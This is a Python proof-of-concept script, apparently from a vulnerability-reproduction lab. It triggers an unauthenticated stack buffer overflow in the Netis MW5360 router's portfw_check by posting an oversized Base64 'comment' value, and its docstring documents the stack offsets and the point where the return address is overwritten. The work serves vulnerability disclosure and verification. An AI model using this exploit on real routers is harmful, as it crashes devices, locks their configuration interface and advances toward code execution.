#!/usr/bin/env python3
"""VULN-mw5360-22 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in
portfw_check() via the skk_set.cgi `comment` form value after Base64decode
(CWE-121).

netis.cgi dispatches skk_set.cgi to skk_set (0x419790) -> loop_set (0x4193b4)
over the 20-byte-entry CGI_SET_FUNC_MAP (0x43b2a0).  The `portFwList` entry
(0x43b2a0 + 22*20 = 0x43b458) resolves to portfw_check (0x418400).

portfw_check's frame is 0x180 bytes; the saved $fp is at $fp+0x178 and the
saved $ra at $fp+0x17c.  The function has TWO independent stack buffers:

    $fp+0x54  0x80 bytes  (ipAddr/proto/extPort/intPort are strcpy'd here,
                           and the decoded comment is appended at +strlen)
    $fp+0x154 0x24 bytes  (only 36 bytes, ends exactly at the saved $fp)

    get_form_value(params, "comment")           0x4185b0
    Base64decode($fp+0x154, comment)            0x4185c8..0x4185d4   <-- no
                                                    bounds check: the decoded
                                                    bytes are written straight
                                                    into the 36-byte slot
    strcpy($fp+0x54+strlen, $fp+0x154)          0x418604

A decoded comment of >= 36 bytes therefore writes over the saved $fp
($fp+0x178) and, from 40 bytes up, over the saved $ra ($fp+0x17c) with
attacker-controlled bytes ('J' = 0x4a4a4a4a).  This is a different buffer and
a different root cause from VULN-mw5360-06 (which overflows the 0x80 buffer at
$fp+0x54 via `ipAddr`).

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie was ever sent);
  3. control: comment = base64("J"*20) (28 b64 chars, 20 decoded bytes, well
     inside the 36-byte slot) -> HTTP 200 ["SUCCESS"], no segv_handler line;
  4. trigger: comment = base64("J"*60) (80 b64 chars, 60 decoded bytes) does
     NOT return ["SUCCESS"] (HTTP 200 + empty body: the CGI dies);
  5. trigger: boa.log gains "./skk_set.cgi(segv_handler+0x40)[0x4071d0]";
  6. post-crash state: the next ordinary skk_set.cgi request returns ["LOCK"];
  7. boa itself is still alive (GET /login.html -> 200).

Observed threshold (out-of-band probe, fresh container per length):
  decoded 20/30/31/32/33/34/35 -> ["SUCCESS"], no segv
  decoded 36/40/44/48/60       -> HTTP 200 empty body + segv_handler line

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port.  That is a lab-only observation helper; on a real
device the segfault is the same.

Usage:
    python3 poc/vuln-mw5360-22-stkof-portfwcheck-comment.py --target http://127.0.0.1:56222
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-22-stkof-portfwcheck-comment.py --target 127.0.0.1 --port 56222
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
CONTROL_DECODED = 20      # well inside the 0x24-byte slot at $fp+0x154
TRIGGER_DECODED = 60      # 60 > 0x24: covers saved $fp and saved $ra
CONTROL_IP = "1.2.3.4"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def skk_set_post(base, comment_value, ip_addr=CONTROL_IP, timeout=10):
    """POST the portFwList=add request with the given `comment` form value."""
    params = {
        "mode_name": "skk_set",
        "app": "virtual",
        "wl_link": "0",
        "portFwList": "add",
        "portFwList_set": "add",
        "ipAddr": ip_addr,
        "proto": "1",
        "extPort": "80",
        "intPort": "80",
        "comment": comment_value,
    }
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv record yet -------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: short comment -> SUCCESS, no crash ----------------------
    ctrl_comment = b64(b"J" * CONTROL_DECODED)
    st, body = skk_set_post(base, ctrl_comment)
    checks.add("control: comment=base64('J'*20) (28 b64 chars) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} b64len={len(ctrl_comment)} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short comment adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. trigger: 60 decoded bytes overflow the 0x24 slot at $fp+0x154 ----
    trig_comment = b64(b"J" * TRIGGER_DECODED)
    st, body = skk_set_post(base, trig_comment)
    checks.add("trigger: comment=base64('J'*60) (80 b64 chars) does not return [\"SUCCESS\"] "
               "(CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body),
               f"HTTP {st} b64len={len(trig_comment)} body={body[:80]!r}")

    # --- 5. trigger evidence: segv_handler line in boa.log -------------------
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join(log2.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2,
               f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 6. post-crash state: the dead CGI left the global lock behind -------
    st, body = skk_set_post(base, b64(b"test"))
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body,
               f"HTTP {st} body={body[:80]!r}")

    # --- 7. boa is still alive ------------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi portFwList=add "
          "comment=base64('J'*60) crashed netis.cgi in portfw_check "
          "(Base64decode into the 0x24-byte stack slot at $fp+0x154): "
          "HTTP 200 empty body, boa.log gained "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> [\"LOCK\"]; "
          "control comment=base64('J'*20) -> [\"SUCCESS\"] and no segv; "
          f"login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
